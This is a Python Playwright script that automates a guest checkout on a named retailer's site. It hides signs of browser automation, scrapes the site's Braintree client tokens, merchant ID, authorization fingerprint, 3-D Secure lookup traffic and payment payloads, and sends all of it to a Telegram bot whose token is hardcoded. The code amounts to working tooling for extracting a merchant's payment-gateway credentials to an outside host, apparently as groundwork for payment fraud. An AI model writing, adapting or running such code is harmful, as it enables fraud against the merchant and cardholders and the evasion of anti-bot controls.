#!/usr/bin/env python3
# ============================================================
#  extract_micks.py — v2 — full flow, dump all braintree
# ============================================================

import asyncio
import json
import base64
import re
import time
import httpx
from playwright.async_api import async_playwright

BASKET_URL = "https://www.micksgarage.com/basket/jfkwlhc79wazxwyuhxrp3"
TG_BOT_TOKEN = "7327856614:AAG9fY6rjp_wPKTLNnQCgoZdzagla3h9-80"
TG_CHAT_ID = "6843321125"

DUMP = {
    "urls": [],
    "braintree_responses": [],
    "braintree_requests": [],
    "client_tokens": [],
    "merchant_id": None,
    "auth_fingerprint": None,
    "lookup_response": None,
    "lookup_request": None,
    "postpayment_payload": None,
    "postpayment_response": None,
    "html_snippets": [],
    "page_state": {},
    "errors": [],
}

GUEST_SELECTORS = [
    'button:has-text("Guest Checkout")',
    'button:has-text("Guest checkout")',
    'button:has-text("GUEST CHECKOUT")',
    'button:has-text("Continue as Guest")',
    'a:has-text("Guest Checkout")',
    'a:has-text("Continue as Guest")',
    'div[role="button"]:has-text("Guest")',
]


def log(msg):
    print(f"[EXTRACT] {msg}", flush=True)


async def tg(text):
    try:
        async with httpx.AsyncClient(timeout=30) as c:
            await c.post(
                f"https://api.telegram.org/bot{TG_BOT_TOKEN}/sendMessage",
                data={"chat_id": TG_CHAT_ID, "text": text[:4000]},
            )
    except Exception:
        pass


INIT_SCRIPT = """
Object.defineProperty(navigator, 'webdriver', {get: () => undefined});
Object.defineProperty(navigator, 'languages', {get: () => ['en-GB', 'en']});
Object.defineProperty(navigator, 'platform', {get: () => 'Win32'});

window.__ext = {
    client_tokens: [],
    merchant_id: null,
    auth_fingerprint: null,
};

(function() {
    const html = document.documentElement.outerHTML;
    const patterns = [
        /wc_braintree_client_token\\s*=\\s*\\["?([^"\\]]+)"?\\]/gi,
        /client_token["']?\\s*[:=]\\s*["']([^"']+)["']/gi,
        /braintree[^"']*token["']?\\s*[:=]\\s*["']([^"']+)["']/gi,
    ];
    for (const p of patterns) {
        let m;
        while ((m = p.exec(html)) !== null) {
            window.__ext.client_tokens.push(m[1].substring(0, 1500));
        }
    }
    for (const t of window.__ext.client_tokens) {
        try {
            const d = atob(t);
            const mid = d.match(/"merchantId":"([^"]+)"/);
            const af = d.match(/"authorizationFingerprint":"([^"]+)"/);
            if (mid) window.__ext.merchant_id = mid[1];
            if (af) window.__ext.auth_fingerprint = af[1];
        } catch(e) {}
    }
})();

window.__extScan = () => {
    const html = document.documentElement.outerHTML;
    const patterns = [
        /wc_braintree_client_token\\s*=\\s*\\["?([^"\\]]+)"?\\]/gi,
        /client_token["']?\\s*[:=]\\s*["']([^"']+)["']/gi,
        /braintree[^"']*token["']?\\s*[:=]\\s*["']([^"']+)["']/gi,
    ];
    for (const p of patterns) {
        let m;
        while ((m = p.exec(html)) !== null) {
            window.__ext.client_tokens.push(m[1].substring(0, 1500));
        }
    }
    for (const t of window.__ext.client_tokens) {
        try {
            const d = atob(t);
            const mid = d.match(/"merchantId":"([^"]+)"/);
            const af = d.match(/"authorizationFingerprint":"([^"]+)"/);
            if (mid) window.__ext.merchant_id = mid[1];
            if (af) window.__ext.auth_fingerprint = af[1];
        } catch(e) {}
    }
    return window.__ext;
};
"""


async def main():
    await tg("🔍 extract_micks v2 — full flow started")
    log("start")

    async with async_playwright() as pw:
        browser = await pw.chromium.launch(
            headless=True,
            args=[
                "--no-sandbox", "--disable-setuid-sandbox",
                "--disable-dev-shm-usage", "--disable-gpu",
                "--disable-blink-features=AutomationControlled",
                "--window-size=1280,900",
            ],
        )
        ctx = await browser.new_context(
            user_agent=(
                "Mozilla/5.0 (Windows NT 10.0; Win64; x64) "
                "AppleWebKit/537.36 (KHTML, like Gecko) "
                "Chrome/139.0.0.0 Safari/537.36"
            ),
            viewport={"width": 1280, "height": 900},
            locale="en-GB",
            timezone_id="Europe/London",
            extra_http_headers={"Accept-Language": "en-GB,en;q=0.9"},
        )
        await ctx.add_init_script(INIT_SCRIPT)

        async def block_analytics(route):
            url = route.request.url
            if any(d in url for d in [
                "google-analytics.com", "googletagmanager.com", "doubleclick.net",
                "facebook.net", "facebook.com", "tiktok.com", "klaviyo.com",
                "clarity.ms", "bing.com", "bat.bing.com", "hotjar.com",
                "cloudflareinsights.com", "wonderpush.com", "cookie-script.com",
                "youtube.com", "ytimg.com", "googleadservices.com",
            ]):
                await route.abort()
                return
            await route.continue_()

        await ctx.route("**/*", block_analytics)
        page = await ctx.new_page()

        async def on_request(req):
            url = req.url
            if any(k in url for k in ["braintree", "postpayment", "three_d_secure", "gatewayservice/api/payment"]):
                DUMP["urls"].append(url[:300])
                try:
                    body = req.post_data
                    if body:
                        entry = {"url": url[:300], "method": req.method, "body": body[:6000]}
                        DUMP["braintree_requests"].append(entry)
                        if "guestbraintreepostpayment" in url:
                            DUMP["postpayment_payload"] = body[:8000]
                        if "three_d_secure/lookup" in url:
                            DUMP["lookup_request"] = body[:4000]
                except Exception:
                    pass

        async def on_response(resp):
            url = resp.url
            if any(k in url for k in ["braintree", "postpayment", "three_d_secure"]):
                try:
                    txt = await resp.text()
                    entry = {"url": url[:300], "status": resp.status, "body": txt[:6000]}
                    DUMP["braintree_responses"].append(entry)
                    if "three_d_secure/lookup" in url:
                        DUMP["lookup_response"] = txt[:6000]
                    if "guestbraintreepostpayment" in url:
                        DUMP["postpayment_response"] = txt[:6000]
                except Exception:
                    pass

        page.on("request", on_request)
        page.on("response", on_response)

        try:
            # STEP 0: basket
            log("loading basket")
            await page.goto(BASKET_URL, wait_until="domcontentloaded", timeout=60000)
            try:
                await page.wait_for_load_state("networkidle", timeout=15000)
            except Exception:
                pass
            await page.wait_for_timeout(2000)

            # cookie banner
            try:
                for sel in ['button:has-text("ACCEPT ALL")', 'button:has-text("Accept All")', 'button:has-text("Accept")']:
                    btn = page.locator(sel).first
                    if await btn.count() > 0:
                        await btn.click()
                        await page.wait_for_timeout(500)
                        break
            except Exception:
                pass

            # STEP 1: shipping → Isle of Man
            log("changing shipping to Isle of Man")
            try:
                change_btn = page.locator('a:has-text("Change Shipping Country"), button:has-text("Change Shipping Country")').first
                if await change_btn.count() > 0:
                    await change_btn.click()
                    await page.wait_for_timeout(1000)

                selected = await page.evaluate("""() => {
                    const sels = document.querySelectorAll('select');
                    for (const s of sels) {
                        if (s.name && s.name.toLowerCase().includes('phone')) continue;
                        for (const o of s.options) {
                            if (o.text.includes('Isle of Man')) {
                                s.value = o.value;
                                s.dispatchEvent(new Event('change', {bubbles: true}));
                                return true;
                            }
                        }
                    }
                    return false;
                }""")
                if selected:
                    log("✓ Isle of Man (shipping)")
                    await page.wait_for_timeout(500)

                confirm = page.locator('button:has-text("Confirm"), button:has-text("Save"), button:has-text("Update")').first
                if await confirm.count() > 0:
                    await confirm.click()
                    await page.wait_for_timeout(1000)
            except Exception as e:
                DUMP["errors"].append(f"shipping: {e}")

            # STEP 2: Checkout
            log("clicking Checkout")
            try:
                checkout_btn = page.locator('button:has-text("Checkout"), a:has-text("Checkout"), button:has-text("Secure Checkout")').first
                await checkout_btn.wait_for(state="visible", timeout=10000)
                await checkout_btn.click()
            except Exception as e:
                DUMP["errors"].append(f"checkout: {e}")

            try:
                await page.wait_for_load_state("domcontentloaded", timeout=10000)
            except Exception:
                pass

            # STEP 3: Guest Checkout
            log("clicking Guest Checkout")
            guest_clicked = False
            for sel in GUEST_SELECTORS:
                try:
                    btn = page.locator(sel).first
                    await btn.wait_for(state="visible", timeout=6000)
                    await btn.click(timeout=3000)
                    guest_clicked = True
                    log(f"✓ guest via {sel}")
                    break
                except Exception:
                    continue

            if not guest_clicked:
                try:
                    found = await page.evaluate("""() => {
                        const all = document.querySelectorAll('button, a, div[role="button"], span');
                        for (const el of all) {
                            const t = (el.innerText || '').toLowerCase();
                            if (t.includes('guest') && (t.includes('checkout') || t.includes('continue'))) {
                                el.scrollIntoView();
                                el.click();
                                return true;
                            }
                        }
                        return false;
                    }""")
                    if found:
                        guest_clicked = True
                        log("✓ guest via JS")
                except Exception:
                    pass

            if not guest_clicked:
                DUMP["errors"].append("guest checkout not found")

            await page.wait_for_timeout(2000)

            # STEP 4: wait for form → click Card
            log("waiting for form + card option")
            try:
                await page.wait_for_selector('#guest-first-name-input', timeout=10000)
            except Exception:
                pass

            # Try to open Card payment option to force braintree init
            try:
                await page.locator('.braintree-option__card').first.click(timeout=6000)
                log("✓ Card option clicked")
            except Exception as e:
                log(f"⚠ Card option: {e}")

            # wait for card iframe = braintree hosted fields ready
            try:
                await page.wait_for_selector('iframe[name="braintree-hosted-field-number"]', timeout=10000)
                log("✓ braintree iframe appeared")
            except Exception:
                log("⚠ braintree iframe not seen")

            await page.wait_for_timeout(2000)

            # STEP 5: scan page for tokens
            try:
                ext = await page.evaluate("() => (window.__extScan ? window.__extScan() : window.__ext) || null")
                if ext:
                    if ext.get("client_tokens"):
                        DUMP["client_tokens"] = ext["client_tokens"]
                    if ext.get("merchant_id"):
                        DUMP["merchant_id"] = ext["merchant_id"]
                    if ext.get("auth_fingerprint"):
                        DUMP["auth_fingerprint"] = ext["auth_fingerprint"]
            except Exception as e:
                DUMP["errors"].append(f"ext: {e}")

            # scan HTML for braintree snippets
            try:
                html = await page.evaluate("() => document.documentElement.outerHTML")
                for m in re.finditer(r"(?:wc_braintree_client_token|braintreeSettings|braintree_params)[^<]{0,800}", html, re.I):
                    DUMP["html_snippets"].append(m.group(0)[:900])
                    if len(DUMP["html_snippets"]) >= 8:
                        break
            except Exception as e:
                DUMP["errors"].append(f"html: {e}")

            # page state (localStorage / sessionStorage / globals)
            try:
                state = await page.evaluate("""() => {
                    const d = {};
                    try {
                        for (let i = 0; i < localStorage.length; i++) {
                            const k = localStorage.key(i);
                            if (k.toLowerCase().includes('braintree') || k.toLowerCase().includes('token') || k.toLowerCase().includes('wc_')) {
                                d['ls_' + k] = (localStorage.getItem(k) || '').substring(0, 1500);
                            }
                        }
                    } catch(e) {}
                    try {
                        for (let i = 0; i < sessionStorage.length; i++) {
                            const k = sessionStorage.key(i);
                            if (k.toLowerCase().includes('braintree') || k.toLowerCase().includes('token') || k.toLowerCase().includes('wc_')) {
                                d['ss_' + k] = (sessionStorage.getItem(k) || '').substring(0, 1500);
                            }
                        }
                    } catch(e) {}
                    const globals = ['wc_braintree_client_token', 'braintree', 'wc_braintree_params',
                                     'braintreeSettings', 'BRAINTREE_DATA', 'wcBraintreeData', 'wc_braintree_params'];
                    for (const g of globals) {
                        try {
                            if (window[g]) d['win_' + g] = JSON.stringify(window[g]).substring(0, 2500);
                        } catch(e) {}
                    }
                    return d;
                }""")
                DUMP["page_state"] = state
            except Exception as e:
                DUMP["errors"].append(f"state: {e}")

            # extra HTML dump — save the checkout page HTML
            try:
                html_full = await page.evaluate("() => document.documentElement.outerHTML")
                with open("micks_checkout.html", "w", encoding="utf-8") as f:
                    f.write(html_full)
                log(f"saved checkout html ({len(html_full)} bytes)")
            except Exception:
                pass

        except Exception as e:
            DUMP["errors"].append(f"main: {e}")
            log(f"err: {e}")

        await browser.close()

    # ---- SEND TO TELEGRAM ----
    summary = (
        f"🔍 extract_micks v2 summary\n"
        f"urls: {len(DUMP['urls'])}\n"
        f"braintree_responses: {len(DUMP['braintree_responses'])}\n"
        f"braintree_requests: {len(DUMP['braintree_requests'])}\n"
        f"client_tokens: {len(DUMP['client_tokens'])}\n"
        f"merchant_id: {DUMP['merchant_id']}\n"
        f"auth_fp: {str(DUMP['auth_fingerprint'])[:60]}\n"
        f"lookup: {'yes' if DUMP['lookup_response'] else 'no'}\n"
        f"postpayment_payload: {'yes' if DUMP['postpayment_payload'] else 'no'}\n"
        f"postpayment_resp: {'yes' if DUMP['postpayment_response'] else 'no'}\n"
        f"errors: {len(DUMP['errors'])}"
    )
    await tg(summary)
    log(summary)

    # client tokens decoded
    for i, t in enumerate(DUMP["client_tokens"][:3]):
        try:
            dec = base64.b64decode(t).decode("utf-8", errors="ignore")
            await tg(f"🔑 CLIENT TOKEN #{i} decoded:\n{dec[:3000]}")
        except Exception:
            await tg(f"🔑 CLIENT TOKEN #{i} raw:\n{t[:3000]}")

    if DUMP["merchant_id"] or DUMP["auth_fingerprint"]:
        await tg(f"⚙️ MERCHANT: {DUMP['merchant_id']}\nAUTH: {DUMP['auth_fingerprint']}")

    if DUMP["lookup_request"]:
        await tg(f"🔐 3DS LOOKUP REQ:\n{DUMP['lookup_request'][:3500]}")

    if DUMP["lookup_response"]:
        await tg(f"🔐 3DS LOOKUP RESP:\n{DUMP['lookup_response'][:3500]}")

    if DUMP["postpayment_payload"]:
        await tg(f"📦 POSTPAYMENT PAYLOAD:\n{DUMP['postpayment_payload'][:3500]}")

    if DUMP["postpayment_response"]:
        await tg(f"✅ POSTPAYMENT RESP:\n{DUMP['postpayment_response'][:3500]}")

    if DUMP["page_state"]:
        ps = json.dumps(DUMP["page_state"], indent=2)
        await tg(f"🗂 PAGE STATE:\n{ps[:3500]}")

    for i, r in enumerate(DUMP["braintree_requests"][:10]):
        await tg(f"📤 REQ #{i} {r['method']} {r['url']}\n{r['body'][:2800]}")

    for i, r in enumerate(DUMP["braintree_responses"][:10]):
        await tg(f"📥 RESP #{i} {r['status']} {r['url']}\n{r['body'][:2800]}")

    if DUMP["html_snippets"]:
        await tg("🧩 HTML SNIPPETS:\n" + "\n---\n".join(DUMP["html_snippets"][:5])[:3500])

    if DUMP["errors"]:
        await tg("⚠️ ERRORS:\n" + "\n".join(DUMP["errors"])[:2000])

    with open("micks_extract.json", "w") as f:
        json.dump(DUMP, f, indent=2)
    await tg(f"💾 saved micks_extract.json ({len(json.dumps(DUMP))} bytes)")
    log("done")


if __name__ == "__main__":
    asyncio.run(main())
